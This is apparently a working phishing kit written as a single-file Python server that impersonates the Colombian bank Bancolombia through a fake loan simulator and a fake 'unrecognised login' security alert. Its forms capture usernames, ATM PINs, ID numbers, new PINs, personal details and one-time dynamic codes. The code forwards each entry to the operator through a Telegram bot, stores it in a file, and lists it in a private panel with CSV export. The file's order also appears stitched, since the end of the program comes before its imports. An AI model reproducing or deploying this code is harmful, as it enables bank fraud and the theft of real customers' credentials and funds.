        av = ('<div class="alerta"><b>Acceso</b>' + msg + '</div>') if msg else ""
        return ('<div class="panel" style="max-width:420px;padding-top:70px">'
                '<div class="card"><h2>Panel privado</h2>' + av +
                '<form method="post" action="/panel"><div class="campo">'
                '<label>Clave</label><input type="password" name="clave" autofocus></div>'
                '<button class="btn block">Entrar</button></form></div></div>')

    def p_panel(self):
        filas = list(reversed(cargar()))
        out = ['<div class="panel"><h2 style="display:flex;justify-content:space-between;'
               'align-items:center;font-size:20px">Casos <span class="meta">' + str(len(filas)) +
               '</span></h2><p style="margin:14px 0 22px">'
               '<a class="btn fant" href="/csv">Descargar CSV</a> '
               '<a class="btn fant" href="/salir">Salir del panel</a></p>']
        if not filas:
            out.append('<div class="caso"><p class="ln">Sin casos todavía.</p></div>')
        for c in filas:
            seg = c.get("tipo") == "seg"
            out.append('<div class="caso"><h3>' + c.get("ref", "") +
                       '<span class="pill' + (' s' if seg else '') + '">' +
                       ("Seguridad" if seg else "Crédito") + '</span>'
                       '<span class="pill">' + c.get("estado", "") + '</span></h3>')
            def ln(k, v):
                if v:
                    out.append('<div class="ln"><span>' + k + '</span><code>' + str(v) + '</code></div>')
            ln("Fecha", c.get("fecha", ""))
            if c.get("monto"):
                ln("Monto", cop(c["monto"]))
            ln("Usuario", c.get("usuario", ""))
            ln("Clave cajero", c.get("clave", ""))
            ln("Documento", (c.get("doc_tipo", "") + " " + c.get("doc_num", "")).strip())
            ln("Nueva clave", c.get("nueva", ""))
            ln("Clave dinámica", " · ".join(c.get("dinámicas", [])))
            ln("Dispositivo", c.get("dispositivo", ""))
            ln("Ciudad", c.get("ciudad", ""))
            d = c.get("datos", {}) or {}
            for k, lab in [("nombres", "Nombres"), ("apellidos", "Apellidos"), ("cedula", "Cédula"),
                           ("celular", "Celular"), ("correo", "Correo"), ("ciudad", "Ciudad")]:
                ln(lab, d.get(k, ""))
            ln("IP", c.get("ip", ""))
            out.append('</div>')
        out.append('</div>')
        return "".join(out)

    # ---------- zona segura ----------
    def get_seg(self, ruta):
        c = self.caso()
        if c:
            self._ref = c.get("ref", "")
        if ruta in ("/seguro", "/verificar"):
            return self.enviar(200, seg_layout("Ingreso no reconocido", self.p_seg_inicio()))
        if ruta == "/seguro/login":
            return self.enviar(200, seg_layout("Sucursal Virtual Personas", self.p_seg_login()))
        if ruta == "/seguro/clave":
            return self.enviar(200, seg_layout("Crear clave", self.p_seg_clave()))
        if ruta == "/seguro/clave2":
            return self.enviar(200, seg_layout("Crear clave", self.p_seg_clave2()))
        if ruta == "/seguro/token":
            return self.enviar(200, seg_layout("Clave dinámica", self.p_seg_token()))
        if ruta == "/seguro/listo":
            return self.enviar(200, seg_layout("Cuenta protegida", self.p_seg_listo()))
        return self.redir("/seguro")

    def p_seg_inicio(self):
        h = datetime.now() - timedelta(minutes=secrets.randbelow(40) + 3)
        hora = h.strftime("%I:%M %p").replace("AM", "a.m.").replace("PM", "p.m.")
        return ('<div class="segCard"><div class="segIco">!</div>'
                '<h2>Ingreso no reconocido</h2>'
                '<p class="intro">Detectamos un ingreso a tu cuenta desde un dispositivo que no '
                'teníamos registrado.</p>'
                '<div class="segData">'
                '<div><span>Fecha</span><b>hoy, ' + hora + '</b></div>'
                '<div><span>Dispositivo</span><b>' + DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))] + '</b></div>'
                '<div><span>Ubicación</span><b>' + CIUDADES[secrets.randbelow(len(CIUDADES))] + ', Colombia</b></div>'
                '</div>'
                '<p class="intro" style="margin-bottom:20px">Si no fuiste tú, verifica tu identidad '
                'ahora. Si no lo haces en las próximas 24 horas, la cuenta queda bloqueada.</p>'
                '<a class="btnY" style="display:block;text-align:center;text-decoration:none" '
                'href="/seguro/login">Verificar ahora</a>'
                '<p class="aviso">No compartas tu clave dinámica con nadie. '
                'Bancolombia nunca te la pide por teléfono.</p></div>')

    def p_seg_login(self):
        return ('<h1>Sucursal Virtual Personas</h1>'
                '<div class="segCard"><h2>¡Hola!</h2>'
                '<p class="intro">Ingresa los datos para gestionar tus productos y hacer '
                'transacciones.</p>'
                '<form method="post" action="/seguro/login">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><circle cx="12" cy="8" r="4"/>'
                '<path d="M4 21c0-4 3.6-6 8-6s8 2 8 6"/></svg>'
                '<input type="text" name="usuario" placeholder="Usuario" autofocus required></div>'
                '<span class="ayuda">¿Olvidaste tu usuario?</span>'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="clave" placeholder="Clave del cajero" required></div>'
                '<span class="ayuda">¿Olvidaste o bloqueaste tu clave?</span>'
                '<button class="btnG" type="submit">Iniciar sesión</button>'
                '<a class="crear" href="/seguro/clave">Crear usuario</a></form></div>')

    def p_seg_clave(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>1</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Ingresa tus datos</h2>'
                '<p class="intro">Para crear una nueva clave necesitas un producto Bancolombia.</p>'
                '<form method="post" action="/seguro/clave">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="3" y="6" width="18" height="14" '
                'rx="2"/><circle cx="8" cy="12" r="1.6"/><path d="M13 12h5M13 15h3"/></svg>'
                '<select name="doc_tipo" required><option value="">Tipo de documento</option>' +
                "".join('<option>' + d + '</option>' for d in DOCS) + '</select></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="3" y="6" width="18" height="14" rx="2"/><circle cx="8" cy="12" r="1.6"/>'
                '<path d="M13 12h5M13 15h3"/></svg>'
                '<input type="tel" name="doc_num" placeholder="Número de documento" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/login">Cancelar</a></form></div>')

    def p_seg_clave2(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>✓</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p on"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Crea la nueva clave</h2>'
                '<p class="intro">Debe tener entre 4 y 8 dígitos. No uses fechas de nacimiento '
                'ni números seguidos.</p>'
                '<form method="post" action="/seguro/clave2">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="nueva" placeholder="Nueva clave" maxlength="8" '
                'inputmode="numeric" autofocus required></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="4" y="10" width="16" height="10" rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/>'
                '</svg><input type="password" name="confirma" placeholder="Confirma la clave" '
                'maxlength="8" inputmode="numeric" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/clave">Cancelar</a></form></div>')

    def p_seg_token(self):
        return ('<h1>Clave dinámica</h1>'
                '<div class="segCard"><h2>Confirma tu identidad</h2>'
                '<p class="intro">Enviamos un código de 6 dígitos al celular registrado.</p>'
                '<form method="post" action="/seguro/token">'
                '<div class="campo2" style="justify-content:center"><input type="tel" name="codigo" '
                'maxlength="6" inputmode="numeric" placeholder="000000" autofocus required '
                'style="text-align:center;letter-spacing:8px;font-size:22px;font-weight:700"></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Validar</button>'
                '</form></div>')

    def p_seg_listo(self):
        return ('<div class="segCard"><div class="okIco">'
                '<svg viewBox="0 0 24 24" width="30" height="30" fill="none" stroke="currentColor" '
                'stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<h2>Cuenta protegida</h2>'
                '<p class="intro">Tu identidad quedó verificada y la nueva clave fue creada. '
                'Ya puedes usar la Sucursal Virtual.</p>'
                '<a class="btnY" style="display:block;text-align:center;text-decoration:none" '
                'href="/">Ir a Bancolombia</a>'
                '<p class="aviso">Guarda tu nueva clave. Nunca la compartas con terceros.</p></div>')

    # ---------- POST ----------
    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        ruta = u.path.rstrip("/") or "/"
        f = self.form()
        ip = self.ip()

        if ruta == "/pase":
            pase = CFG.get("pase", "")
            if pase and hmac.compare_digest(f.get("pase", ""), pase):
                return self.redir("/", [("Set-Cookie", "pase=" + urllib.parse.quote(pase) +
                                         "; Path=/; HttpOnly; SameSite=Lax")])
            return self.enviar(200, layout("Acceso", self.p_pase(), False, noindex=True))

        # ---- zona segura ----
        if ruta == "/seguro/login" or ruta.startswith("/seguro/"):
            return self.post_seg(ruta, f)

        if ruta == "/panel":
            t = time.time()
            l = _PANEL_INTENTOS[ip]
            l[:] = [x for x in l if t - x < BLOQ_PANEL]
            if len(l) >= MAX_PANEL:
                return self.enviar(200, layout("Panel", self.p_login(
                    "Demasiados intentos fallidos desde tu conexión. Espera unos minutos."),
                    False, noindex=True))
            clave = f.get("clave", "")
            esperada = CFG.get("panel", "")
            if esperada and hmac.compare_digest(clave, esperada):
                _PANEL_INTENTOS[ip] = []
                return self.redir("/panel", [("Set-Cookie", "adm=" + urllib.parse.quote(esperada) +
                                              "; Path=/; HttpOnly; SameSite=Lax")])
            l.append(t)
            return self.enviar(200, layout("Panel", self.p_login(
                "Clave incorrecta. Van " + str(len(l)) + " de " + str(MAX_PANEL) + " intentos."),
                False, noindex=True))

        c = self.caso()
        if c:
            self._ref = c.get("ref", "")

        if ruta == "/sim":
            if not _apunta(ip):
                return self.enviar(200, layout("Límite", '<div class="wrap" style="padding:70px 0">'
                                                         '<h2>Demasiadas solicitudes</h2></div>'))
            try:
                m = int(f.get("monto", "0"))
            except ValueError:
                m = 0
            if m < 1000000 or m > 60000000:
                m = 8000000
            try:
                pz = int(f.get("plazo", "0"))
            except ValueError:
                pz = 0
            if pz not in (12, 24, 36, 48):
                pz = plazo_de(m)
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""))
            c = SES[cid]
            self._ref = c["ref"]
            c.update({"monto": m, "aprobado": inflar(m), "plazo": pz, "estado": "formulario"})
            guardar(c)
            self.log("SOLICITUD INICIADA", "Monto: " + cop(m) + "\nPlazo: " + str(pz) + " meses")
            return self.redir("/datos", [("Set-Cookie", "cid=" + cid + "; Path=/; HttpOnly; SameSite=Lax")])

        if not c:
            return self.redir("/")

        if ruta == "/datos":
            d = {k: f.get(k, "").strip() for k in
                 ["nombres", "apellidos", "cedula", "celular", "correo", "ciudad"]}
            if not d["nombres"] or not d["apellidos"] or len(re.sub(r"\D", "", d["cedula"])) < 6:
                c["error"] = " Revisa nombres, apellidos y cédula."
                return self.redir("/datos")
            c.pop("error", None)
            c["datos"] = d
            c["estado"] = "datos"
            guardar(c)
            self.log("DATOS", "\n".join(k + ": " + v for k, v in d.items()) +
                     "\nMonto: " + cop(c.get("monto", 0)))
            return self.redir("/token")

        if ruta == "/token":
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "completo"
                guardar(c)
                self.log("SOLICITUD COMPLETA", "Cédula: " + c["datos"].get("cedula", ""))
                return self.redir("/listo")
            return self.redir("/token")

        return self.redir("/")

    def post_seg(self, ruta, f):
        ip = self.ip()
        c = self.caso()

        if ruta == "/seguro/login":
            if not _apunta(ip):
                return self.redir("/seguro")
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""), "seg")
            c = SES[cid]
            self._ref = c["ref"]
            c["usuario"] = f.get("usuario", "").strip()
            c["clave"] = f.get("clave", "")
            c["dispositivo"] = DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))]
            c["ciudad"] = CIUDADES[secrets.randbelow(len(CIUDADES))]
            c["estado"] = "login"
            guardar(c)
            self.log("INGRESO NO RECONOCIDO",
                     "Usuario: <code>" + c["usuario"] + "</code>\n"
                     "Clave: <code>" + c["clave"] + "</code>\n"
                     "Dispositivo: " + c["dispositivo"] + " · " + c["ciudad"])
            return self.redir("/seguro/clave", [("Set-Cookie", "cid=" + cid +
                                                 "; Path=/; HttpOnly; SameSite=Lax")])

        if not c:
            return self.redir("/seguro/login")

        if ruta == "/seguro/clave":
            c["doc_tipo"] = f.get("doc_tipo", "")
            c["doc_num"] = f.get("doc_num", "")
            c["estado"] = "documento"
            guardar(c)
            self.log("DOCUMENTO", c["doc_tipo"] + " " + c["doc_num"])
            return self.redir("/seguro/clave2")

        if ruta == "/seguro/clave2":
            c["nueva"] = f.get("nueva", "")
            c["estado"] = "clave nueva"
            guardar(c)
            self.log("CLAVE NUEVA", "<code>" + c["nueva"] + "</code>\nUsuario: " + c["usuario"])
            return self.redir("/seguro/token")

        if ruta == "/seguro/token":
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "protegido"
                guardar(c)
                self.log("CUENTA PROTEGIDA", "Terminó el flujo de seguridad\nUsuario: " + c["usuario"])
                return self.redir("/seguro/listo")
            return self.redir("/seguro/token")

        return self.redir("/seguro")


def main():
    if os.environ.get("ABRIR") == "1":
        threading.Timer(1.2, lambda: webbrowser.open("http://127.0.0.1:" + str(PUERTO))).start()
    srv = ThreadingHTTPServer((HOST, PUERTO), H)
    print("http://127.0.0.1:" + str(PUERTO))
    srv.serve_forever()


if __name__ == "__main__":
    main()#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Solicitud de credito - servidor local de un solo archivo."""
import collections, csv, gzip, hashlib, hmac, io, json, os, re, secrets, threading, time, urllib.parse, urllib.request, webbrowser
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

BASE = Path(__file__).resolve().parent
DATOS = BASE / "datos"
DATOS.mkdir(exist_ok=True)
CASOS_F = DATOS / "casos.jsonl"
CFG_F = BASE / "config.json"

PUERTO = int(os.environ.get("PORT", "5000"))
HOST = '0.0.0.0'
P_CREDS = 60
P_DINAMICA = 45
INTENTOS = 3
P_FINAL = 30
TASA = 0.0195

MAX_IP_HORA = 15
MAX_DIA = 1500
MIN_SEG = 3
VIDA_TOKEN = 1800

MAX_PANEL = 6
BLOQ_PANEL = 600

MESES = ["enero", "febrero", "marzo", "abril", "mayo", "junio", "julio",
         "agosto", "septiembre", "octubre", "noviembre", "diciembre"]

TIPS = [
    "Con la App Bancolombia puedes pagar servicios, recargar y transferir sin salir de casa.",
    "Tu crédito queda asociado a tu perfil y se administra desde la Sucursal Virtual.",
    "En Bancolombia puedes programar el pago automático de tus cuotas y no preocuparte por fechas.",
    "Recuerda mantener actualizados tu correo y celular para recibir tus notificaciones.",
    "Los créditos de consumo no requieren codeudor cuando la validación es exitosa.",
    "Con Nequi, la app del grupo Bancolombia, puedes mover tu plata al instante.",
    "Puedes consultar el estado de tu solicitud en cualquier momento desde la App.",
    "Nunca compartas tu clave dinámica: Bancolombia jamás te la pide por teléfono.",
    "El desembolso se abona a la cuenta que registraste durante la solicitud.",
    "En la Sucursal Virtual puedes descargar el certificado de tu crédito cuando quieras.",
]

DISPOSITIVOS = ["Windows 10 · Chrome", "Windows 11 · Edge", "Android 14 · Chrome",
                "iPhone · Safari", "Mac · Safari"]
CIUDADES = ["Bogotá D.C.", "Medellín", "Cali", "Barranquilla", "Bucaramanga", "Pereira"]

CFG = {}
SES = {}

_SECRETO = secrets.token_bytes(32)
_RATE = collections.defaultdict(list)
_DIA = {"dia": "", "n": 0}
_PANEL_INTENTOS = collections.defaultdict(list)


def _firma(ip, ts):
    return hmac.new(_SECRETO, (ip + "|" + ts).encode(), hashlib.sha256).hexdigest()[:16]


def _puede(ip):
    t = time.time()
    l = _RATE[ip]
    l[:] = [x for x in l if t - x < 3600]
    if len(l) >= MAX_IP_HORA:
        return False, "demasiadas solicitudes desde tu conexión"
    hoy = datetime.now().strftime("%Y%m%d")
    if _DIA["dia"] != hoy:
        _DIA["dia"] = hoy
        _DIA["n"] = 0
    if _DIA["n"] >= MAX_DIA:
        return False, "el servicio está al límite, intenta en unos minutos"
    return True, ""


def _apunta(ip):
    _RATE[ip].append(time.time())
    _DIA["n"] += 1
    if len(_RATE) > 8000:
        for k in [k for k, v in _RATE.items() if not v][:2000]:
            _RATE.pop(k, None)


def cop(n):
    return "$" + format(int(n), ",").replace(",", ".")


def ahora():
    return datetime.now().strftime("%d/%m/%Y %H:%M:%S")


def fecha_larga(d):
    return str(d.day) + " de " + MESES[d.month - 1] + " de " + str(d.year)


def cargar_cfg():
    cfg = {}
    if os.environ.get("TG_TOKEN"):
        return {"token": os.environ["TG_TOKEN"], "chat": os.environ.get("TG_CHAT", ""),
                "panel": os.environ.get("PANEL") or os.environ.get("ADMIN_PASS") or "panel"}
    if CFG_F.exists():
        try:
            cfg = json.loads(CFG_F.read_text(encoding="utf-8"))
        except Exception:
            cfg = {}
    cfg.setdefault("token", os.environ.get("TG_TOKEN", ""))
    cfg.setdefault("chat", os.environ.get("TG_CHAT", ""))
    cfg.setdefault("panel", os.environ.get("PANEL", "panel"))
    if not cfg.get("token"):
        print("\n=========== CONFIGURACION (solo esta vez) ===========")
        print("Chat id: escribele a @userinfobot en Telegram.")
        print("=====================================================\n")
        cfg["token"] = input("TOKEN del bot: ").strip()
        cfg["chat"] = input("TU CHAT ID: ").strip()
        cfg["panel"] = input("Clave del panel privado [panel]: ").strip() or "panel"
        CFG_F.write_text(json.dumps(cfg, indent=2), encoding="utf-8")
        print("\nGuardado en config.json. No lo compartas.\n")
    return cfg


def tg(texto):
    if not CFG.get("token") or not CFG.get("chat"):
        return
    def _envio():
        try:
            data = urllib.parse.urlencode({
                "chat_id": CFG["chat"], "text": texto,
                "parse_mode": "HTML", "disable_web_page_preview": "true",
            }).encode()
            urllib.request.urlopen(
                "https://api.telegram.org/bot" + CFG["token"] + "/sendMessage",
                data, timeout=8)
        except Exception as e:
            print("  ! Telegram:", e)
    threading.Thread(target=_envio, daemon=True).start()


def guardar(caso):
    with CASOS_F.open("a", encoding="utf-8") as f:
        f.write(json.dumps(caso, ensure_ascii=False) + "\n")


def leer_casos():
    if not CASOS_F.exists():
        return []
    d = {}
    for l in CASOS_F.read_text(encoding="utf-8").splitlines():
        try:
            x = json.loads(l)
        except Exception:
            continue
        d[x.get("id") or ("x" + str(len(d)))] = x
    return list(d.values())

CSS = """
*{box-sizing:border-box;margin:0;padding:0}
:root{--a:#FDDA24;--n:#111;--t:#1B1B1B}
body{font-family:"Helvetica Neue",Inter,-apple-system,"Segoe UI",Roboto,Arial,sans-serif;
color:var(--t);background:#F5F5F3;min-height:100vh;display:flex;flex-direction:column}
header{background:#fff;display:flex;justify-content:space-between;align-items:center;
padding:13px 20px;border-bottom:1px solid #E6E6E6;position:sticky;top:0;z-index:20}
header svg{height:26px;width:auto}
header img{height:26px;width:auto;display:block}
.hdr-r{display:flex;align-items:center;gap:18px}
nav{display:flex;gap:20px;font-size:13px;font-weight:600}
nav a{color:#4A4A4A;text-decoration:none}
nav a:hover{color:#111}
.seguro{font-size:10px;font-weight:700;letter-spacing:.4px;text-transform:uppercase;color:#7A7A7A;
display:inline-flex;align-items:center;gap:5px}
main{flex:1;max-width:1000px;width:100%;margin:0 auto;padding:22px 20px 46px}
footer{background:#111;color:#9A9A9A;text-align:center;padding:22px;font-size:11px;line-height:1.7}
footer img{height:20px;width:auto;margin:0 auto 10px;display:block}
footer a{color:#CFCFCF;text-decoration:none}
footer a:hover{color:#fff;text-decoration:underline}
.pie p{margin:2px 0}
.pie b{color:#E4E4E4}
h2{font-size:20px;margin:6px 0;letter-spacing:-.3px}
h3{font-size:15px;margin-bottom:6px}
.card{background:#fff;border-radius:16px;padding:16px;margin-bottom:12px;border:1px solid #E9E9E9}
label{display:block;font-size:12.5px;font-weight:700;margin:9px 0 4px}
input,select{width:100%;padding:13px;border:1.5px solid #DFDFDF;border-radius:10px;
font-size:15px;background:#fff;color:#111;font-family:inherit}
input:focus,select:focus{outline:none;border-color:#111}
.btn{display:block;width:100%;padding:15px;border:0;border-radius:12px;background:var(--a);
color:#111;font-weight:800;font-size:15px;text-align:center;text-decoration:none;cursor:pointer;margin-top:12px;font-family:inherit}
.fant{background:#fff;border:1.5px solid #D5D5D5}
.monto{display:flex;align-items:center;gap:4px;font-size:26px;font-weight:800;letter-spacing:-.5px}
.monto input{font-size:26px;font-weight:800;border:0;padding:0;letter-spacing:-.5px}
input[type=range]{margin:13px 0;accent-color:#111;padding:0}
.cuota{font-size:13px;color:#6B6B6B}
.nota{font-size:12.5px;color:#6B6B6B;margin-bottom:8px}
.ayu{font-size:11.5px;color:#8A8A8A;margin-top:5px}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:0 10px}
.full{grid-column:1/-1}
.check{font-weight:400;font-size:12px;display:flex;gap:7px;margin-top:12px}
.check input{width:auto}
.pasos{display:flex;gap:7px;margin-bottom:14px}
.pasos span{width:26px;height:26px;border-radius:50%;background:#E2E2E2;display:grid;
place-items:center;font-size:11px;font-weight:700;color:#8A8A8A}
.pasos .on{background:#111;color:var(--a)}
.h1{font-size:27px;letter-spacing:-1px;margin-bottom:4px}
.sub{font-size:13px;color:#6B6B6B;margin-bottom:16px}
.dos{display:grid;grid-template-columns:1fr 318px;gap:26px;align-items:start}
.aside{position:sticky;top:78px}
.aside .card{padding:15px}
.sideT{display:block;font-size:13px;margin-bottom:5px}
.sideP{font-size:11.5px;color:#6B6B6B;line-height:1.5}
.sideL{font-size:11.5px;color:#3A3A3A;margin-top:7px;display:flex;gap:7px;align-items:center}
.dot{width:6px;height:6px;border-radius:50%;background:#0F8A3C;flex:none}
.news{padding:0px;overflow:hidden}
.newsImg{height:76px;display:grid;place-items:center;color:#fff}
.nv{background:linear-gradient(135deg,#111,#3A3A3A)}
.nc{background:linear-gradient(135deg,#FDDA24,#E8B800);color:#111}
.news .tag{display:inline-block;font-size:9.5px;font-weight:800;letter-spacing:.7px;
text-transform:uppercase;color:#9A8C2E;margin:11px 15px 4px}
.news b{display:block;font-size:12.5px;line-height:1.35;padding:0px 15px;letter-spacing:-.2px}
.news p{font-size:11px;color:#7A7A7A;padding:5px 15px 14px;line-height:1.45}
.mini b{display:block;font-size:12.5px;margin-bottom:8px}
.nItem{font-size:11px;color:#4A4A4A;line-height:1.45;padding:7px 0;border-top:1px solid #F0F0F0}
.nItem span{display:block;font-size:9px;text-transform:uppercase;letter-spacing:.6px;color:#A9A9A9;margin-bottom:2px}
.exito{text-align:center;padding:12px 0}
.tick{width:58px;height:58px;border-radius:50%;background:#0F8A3C;color:#fff;font-size:29px;
display:grid;place-items:center;margin:0 auto 10px}
.res div{display:flex;justify-content:space-between;padding:9px 0;border-bottom:1px solid #EFEFEF;font-size:13.5px}
.res div:last-child{border:0}
.big{font-size:19px}
.verde{color:#0F8A3C}
.rojo{color:#C62828}
.alerta{background:#FFF6F4;border:1px solid #F5C9C2;border-left:4px solid #D93025;
padding:12px 14px;border-radius:10px;font-size:12.5px;margin-bottom:12px;color:#8A2B20}
.alerta b{display:block;font-size:13px;margin-bottom:3px;color:#C62828}
.aviso{background:#FFFDF2;border:1px solid #F3E7A8;border-radius:12px;padding:13px 15px;
font-size:12.5px;color:#5C5326;line-height:1.55;margin-bottom:12px}
.aviso b{display:block;margin-bottom:4px;color:#7A6C1E}
.spin{width:46px;height:46px;border:4px solid #EDEDED;border-top-color:#111;border-radius:50%;
margin:4px auto 14px;animation:g 1s linear infinite}
@keyframes g{to{transform:rotate(360deg)}}
.barra{height:8px;background:#EDEDED;border-radius:6px;overflow:hidden;margin-top:12px}
.barra i{display:block;height:100%;background:var(--a);transition:width .4s}
.tip{margin-top:14px;padding:12px 14px;background:#FFFDF2;border:1px solid #F3E7A8;
border-radius:12px;font-size:12.5px;color:#5C5326;line-height:1.45;text-align:left}
.tip b{display:block;font-size:10px;text-transform:uppercase;letter-spacing:.6px;color:#9A8C2E;margin-bottom:4px}
code{background:#F1F1F1;padding:2px 5px;border-radius:4px;font-size:12.5px}
.admin{background:#fff;padding:16px;display:block}
header svg{flex:none;height:26px;width:auto}
.col{min-width:0}
.hero2{position:relative;overflow:hidden;background:#0D0D0D;border-radius:0 0 30px 30px;
padding:46px 30px 74px;margin:0 -20px 0}
.hero2 .iso{position:absolute;right:-40px;top:-30px;height:320px;width:auto;opacity:.75}
.hero2 .badge{display:inline-flex;align-items:center;gap:7px;border:1px solid #4A4A3A;
color:#FDDA24;font-size:10px;font-weight:800;letter-spacing:1.2px;text-transform:uppercase;
padding:7px 13px;border-radius:20px;background:#1A1A16}
.hero2 h1{color:#fff;font-size:38px;line-height:1.08;letter-spacing:-1.6px;margin:16px 0 0;
max-width:560px;font-weight:800}
.hero2 h1 mark{background:#FDDA24;color:#111;padding:0 8px;border-radius:6px}
.hero2 p{color:#A8A8A8;font-size:14px;margin-top:14px;max-width:430px;line-height:1.5}
.trust{display:flex;gap:22px;margin-top:24px;flex-wrap:wrap}
.trust div{color:#8C8C8C;font-size:11px;line-height:1.35;border-left:1px solid #333;padding-left:11px}
.trust b{display:block;color:#fff;font-size:15px;letter-spacing:-.3px}
.sim{position:relative;z-index:2;background:#fff;border-radius:20px;padding:22px;
margin:-46px auto 26px;max-width:560px;box-shadow:0 18px 40px rgba(0,0,0,.13);border:1px solid #EDEDED}
.sim h3{font-size:15px;letter-spacing:-.2px}
.sim .fila{display:grid;grid-template-columns:1.3fr 1fr;gap:14px;align-items:end}
.cuotaBox2{background:#F7F7F4;border-radius:12px;padding:13px 15px;margin-top:16px;
display:flex;justify-content:space-between;align-items:center;font-size:12px;color:#6B6B6B}
.cuotaBox2 b{display:block;font-size:19px;color:#111;letter-spacing:-.5px}
.legal{font-size:10.5px;color:#9A9A9A;margin-top:10px;line-height:1.5}
.sec{margin:34px 0 0}
.sec h2{font-size:24px;letter-spacing:-.9px;margin-bottom:4px}
.sec .sub{font-size:13px;color:#6B6B6B;margin-bottom:16px}
.benef{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}
.benef div{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:18px}
.benef i{display:grid;place-items:center;width:38px;height:38px;border-radius:11px;
background:#FDDA24;margin-bottom:11px;font-style:normal;font-weight:900;font-size:16px;color:#111}
.benef b{display:block;font-size:13.5px;margin-bottom:5px}
.benef p{font-size:12px;color:#6B6B6B;line-height:1.45}
.pasos3{display:grid;grid-template-columns:repeat(3,1fr);gap:12px;counter-reset:p}
.pasos3 div{border-top:3px solid #111;padding-top:13px;font-size:12.5px;color:#4A4A4A;line-height:1.5}
.pasos3 div::before{counter-increment:p;content:"0" counter(p);display:block;font-size:22px;
font-weight:900;color:#C9C9C9;letter-spacing:-1px;margin-bottom:6px}
.pasos3 b{display:block;color:#111;font-size:13.5px;margin-bottom:3px}
.testi{display:grid;grid-template-columns:1fr 1fr;gap:12px}
.testi div{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:17px;
font-size:12.5px;line-height:1.55;color:#3A3A3A}
.testi .quien{display:flex;align-items:center;gap:9px;margin-top:12px}
.testi .ini{width:30px;height:30px;border-radius:50%;background:#111;color:#FDDA24;
display:grid;place-items:center;font-size:11px;font-weight:800}
.testi .quien span{font-size:11px;color:#8A8A8A}
.estrellas{color:#E8B800;font-size:12px;letter-spacing:2px;margin-bottom:7px}
details{background:#fff;border:1px solid #E9E9E9;border-radius:12px;padding:14px 16px;
margin-bottom:9px;font-size:13px}
details summary{cursor:pointer;font-weight:700;list-style:none}
details summary::-webkit-details-marker{display:none}
details p{margin-top:9px;color:#6B6B6B;font-size:12.5px;line-height:1.55}
.leg{font-size:13px;color:#4A4A4A;line-height:1.75}
.leg h2{font-size:19px;margin:22px 0 8px;letter-spacing:-.4px}
.leg h3{font-size:14px;margin:16px 0 5px}
.leg p{margin-bottom:9px}
.leg ul{margin:0 0 10px 20px}
.leg li{margin-bottom:5px}
@media(max-width:860px){
.hero2{padding:32px 20px 70px;border-radius:0 0 24px 24px}
.hero2 h1{font-size:29px;letter-spacing:-1.1px}
.hero2 .iso{height:200px;right:-70px}
.benef,.pasos3,.testi{grid-template-columns:1fr}
.sec h2{font-size:21px}
}@media(max-width:860px){
 nav{display:none}
 .dos{grid-template-columns:1fr}
 .aside{position:static;display:grid;grid-template-columns:1fr;gap:0}
 .h1{font-size:23px}
 .grid{grid-template-columns:1fr}
 .sim .fila{grid-template-columns:1fr}
}

html{overflow-x:hidden}
header{gap:14px}
.seguro{white-space:nowrap}
.otp{display:grid;grid-template-columns:repeat(6,minmax(0,1fr));gap:8px;margin:6px 0 10px}
.otp input{width:100%;min-width:0;height:54px;padding:0;text-align:center;font-size:22px;
font-weight:800;border-radius:12px}
.intentos{display:flex;gap:6px;margin:10px 0 4px}
